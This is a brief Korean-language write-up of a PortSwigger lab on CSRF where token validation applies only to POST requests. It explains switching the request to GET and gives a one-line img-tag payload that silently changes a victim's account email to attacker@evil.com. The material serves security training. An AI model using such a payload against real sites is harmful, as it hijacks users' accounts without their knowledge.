# 토큰 검증이 요청 메서드에 따라 달라지는 CSRF

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

토큰 검증이 POST에서만 동작. GET으로 바꿔 우회.

## 풀이

요청을 GET으로 보내면 토큰을 검사하지 않는다.

```
<img src="https://VICTIM/my-account/change-email?email=attacker@evil.com">
```

## 포인트

- 메서드에 따라 검증이 갈리는 구현 결함.
